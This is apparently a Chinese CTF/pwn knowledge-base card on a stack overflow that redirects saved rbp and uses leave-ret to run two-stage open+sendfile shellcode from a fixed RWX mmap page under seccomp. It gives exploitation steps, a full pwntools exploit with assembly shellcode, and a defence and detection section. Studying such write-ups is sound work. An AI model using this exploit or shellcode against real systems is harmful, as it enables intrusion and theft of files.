---
id: binary-pwn-stack-leave-ret-rwx-mmap-read-wrapper-shellcode-sendfile
title: 栈溢出改 saved rbp 指向预 mmap 的 RWX 页并返回 read 包装函数：二段写入 open+sendfile shellcode，leave-ret 直接执行（seccomp 禁 execve）
type: scenario
domain: binary
path: binary/pwn/stack
technique: leave-ret-saved-rbp-rwx-mmap-read-wrapper-shellcode-sendfile
tags:
- pwn
- stack
- stack-overflow
- stack-pivot
- leave-ret
- mmap
- rwx
- shellcode
- seccomp
- orw
- sendfile
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1163
  verified_at: '2026-12-13T14:24:19+08:00'
  notes: 已对照原文全文与27张截图核对：main 预 mmap 固定地址 RWX 页、read 0x80 溢出改 saved rbp 与返回 read 包装函数、二段 open+sendfile shellcode 的布局与原文 exp 一致；其余挑战跳过理由已抽查既有覆盖卡成立
url: /docs/binary/pwn/stack/binary-pwn-stack-leave-ret-rwx-mmap-read-wrapper-shellcode-sendfile/
draft: false
kb_aliases:
- saved rbp 改 mmap RWX 页
- mmap 固定地址二段 shellcode
- read 包装函数写 shellcode
- leave ret 执行 RWX 页
- open+sendfile 读 flag
- seccomp 禁 execve shellcode 变体
---

## 一句话结论

程序在 main 里预先 `mmap` 了一块地址固定（如 0x166000）、权限 RWX 的匿名页，漏洞函数用 `read(0, buf, 0x80)` 写入 0x40 字节栈缓冲区形成溢出时，可以只覆盖 saved rbp 与返回地址：把 saved rbp 设为 `mmap_addr+0x40`、返回地址设为二进制内的 read 包装函数，第二轮 read 就会把 `open("flag")+sendfile(1,fd,0,0x100)` 的 shellcode 写进 mmap 页；包装函数 `leave; ret` 时栈被搬到 mmap 上并把控制流跳到刚写入的 shellcode，在 seccomp 禁止 execve 的环境下直接外带 flag。

## 原理

- **可执行落点是程序给的**：main 中 `mmap((void*)0x166000, 0x1000, 7, 34, -1, 0)`，`prot=7` 即 `PROT_READ|PROT_WRITE|PROT_EXEC`，`flags=0x22` 即 `MAP_PRIVATE|MAP_ANONYMOUS`——固定地址、可写可执行，反汇编即可读出，无需泄露。
- **溢出布局**：漏洞函数 `char buf[64]; ...; read(0, buf, 0x80)`，buf 起点为 `[rbp-0x40]`；0x80 的读取长度覆盖 0x40 字节缓冲后正好到达 saved rbp（+0x40）与返回地址（+0x48）。第一段 payload 为 `'a'*0x40 + p64(mmap_addr+0x40) + p64(my_read)`。
- **leave-ret 的栈搬运**：函数尾声 `leave` = `mov rsp,rbp; pop rbp`，`ret` = `pop rip`。saved rbp 被改成 `mmap_addr+0x40` 后，`leave` 使 rbp=mmap+0x40、`ret` 跳到 read 包装函数 `my_read`。`my_read` 同样是 `read(0, [rbp-0x40], 0x80)` 的 rbp 相对读，此时缓冲区正好落在 mmap 页起点，第二段数据（shellcode）被写进可执行页。
- **第二段布局**：shellcode 后 `ljust(0x48, b'\x90')` 再放 `p64(mmap_addr)`，补到 0x80。`my_read` 返回时再次 `leave; ret`：rsp=mmap+0x40，`pop rbp` 吃掉 0x40~0x47 的 8 个 NOP，`ret` 从 0x48 取出 `mmap_addr` 跳回页首，执行刚写入的 shellcode。
- **seccomp 迫使走 ORW**：程序先执行沙盒初始化（seccomp），禁止 execve 一类逃逸系统调用。shellcode 因此不弹 shell，而是 `open("flag", O_RDONLY)` 后 `sendfile(1, fd, NULL, 0x100)`——sendfile 在内核里把文件内容直接拷到 stdout，只需 open/sendfile 两个系统调用，比 open/read/write 更短，也不依赖 fd 3 的假设（fd 来自 open 的返回值 rax）。
- **为什么一阶段不够**：溢出到返回地址的空间只有 16 字节左右，放不下完整 shellcode；而程序自带 RWX 页与 rbp 相对 read，天然构成"写第二段再跳过去"的两阶段通道。

## 触发条件

- 栈溢出可覆盖 saved rbp 与返回地址（缓冲区到 rbp 的偏移已知，本例 0x40）。
- 程序在进入漏洞函数前已经 `mmap` 一块地址固定、含 PROT_EXEC 的匿名页，且地址可从反汇编读出。
- 二进制内存在可用作第二段的 read 包装函数，其读取缓冲为 `rbp-偏移` 且偏移与目标页布局匹配，可被 `ret` 直接进入。
- 程序交互在溢出后仍存活，能再接收一次输入（第二段 shellcode）。
- seccomp 等沙盒禁止 execve 系逃逸，但放行 open/sendfile（或可换 open/read/write）。
- flag 路径已知（本例 `flag`，放栈上）。

## 利用步骤

1. 反汇编确认 `mmap` 的地址/权限与漏洞函数的栈布局，记录 `mmap_addr`、缓冲区到 saved rbp 的偏移、read 包装函数地址。
2. 第一段发送 `b'a'*0x40 + p64(mmap_addr+0x40) + p64(my_read)`。
3. 用 pwntools `asm` 生成 open+sendfile shellcode，`ljust(0x48, b'\x90') + p64(mmap_addr)` 补齐到 0x80 作为第二段发送。
4. 包装函数返回后 `leave; ret` 跳到 mmap 页执行 shellcode，`open` 文件并 `sendfile` 到 stdout，接收 flag。
5. 若目标 fd 环境不同，改用 `open` 返回值作 sendfile 的 in_fd（本例 shellcode 已用 rax）。

## PoC

```python
from pwn import *
context(os='linux', arch='amd64', log_level='debug')

mmap_addr = 0x166000      # main 中 mmap(0x166000, 0x1000, 7, 34, -1, 0)
my_read   = 0x4012CC      # read(0, [rbp-0x40], 0x80) 包装函数

# 第一段：覆盖 saved rbp 与返回地址
payload = b'a' * 0x40 + p64(mmap_addr + 0x40) + p64(my_read)
payload = payload.ljust(0x80, b'a')
p.send(payload)

# 第二段：open("flag") + sendfile(1, fd, NULL, 0x100)
shellcode = '''
    push 0x67616c66        /* "flag" */
    push 2
    pop rax                /* open */
    mov rdi, rsp
    xor esi, esi           /* O_RDONLY */
    cdq
    syscall
    mov r10d, 0x100
    mov rsi, rax           /* fd = open 返回值 */
    push 40
    pop rax                /* sendfile */
    push 1
    pop rdi                /* stdout */
    cdq
    syscall
'''
shellcode = asm(shellcode)
shellcode = shellcode.ljust(0x48, b'\x90') + p64(mmap_addr)  # +0x48 返回地址=页首
shellcode = shellcode.ljust(0x80, b'a')
p.send(shellcode)
p.interactive()
```

说明：第二段偏移需按包装函数的缓冲偏移校准（本例为 `rbp-0x40`，与 mmap 起点重合）；<0x48> 处必须放 `mmap_addr` 让第二次 `leave; ret` 跳回页首。原文在相同结构的目标上打通并拿到 flag。

## 变体与关联

- **跳板机制变体**：`[[binary-pwn-sandbox-escape-jmprsp-mmap-wx-two-stage-orw]]` 用 `jmp rsp` + `sub rsp` 回跳缓冲区，stage1 显式 `read+call rax` 写入 mmap；本卡是 saved rbp 改向 + 返回 read 包装函数的 `leave-ret` 隐式搬运，无需 jmp rsp gadget，二段布局也不同。
- **同思路的 BSS 版**：`[[binary-pwn-stack-0x10-two-round-read-relay-bss-pivot]]` 用相同“改 saved rbp + 返回 read 入口”的接力把 ROP 链搬进 BSS；本卡目标是预 mmap 的 RWX 页，直接执行 shellcode 而非 ROP。
- **seccomp 下 syscall 选择**：execve 被禁时可用 sendfile/splice/readv 等替代输出，见 `[[binary-pwn-sandbox-escape-orw-missing-read-sendfile-preadv-mmap]]`、`[[binary-pwn-sandbox-escape-seccomp-inverted-blocklist-openat-sendfile]]`。
- **fake rbp 过检查**：若要求 rbp 形态合法才能到达 ret，可参考 `[[binary-pwn-stack-fake-rbp-check-seccomp-orw]]`。

## 检测与防御

- **防御**：编译期开启栈保护（Canary）阻断连续覆盖 saved rbp/返回地址；`mmap` 不请求 PROT_EXEC（W^X），需要执行时改用 mprotect 并对区域做白名单；seccomp 在 execve 之外同时限制 open/sendfile 等外带通道；固定地址 RWX 页本身应视为高风险设计。
- **检测（利用侧特征）**：进程向匿名可执行页写入后立即跳转；短时间内两次 read 且第二次内容呈 shellcode 特征（`push 0x67616c66`/`syscall` 字节序列）；seccomp 日志中 open+sendfile 组合。
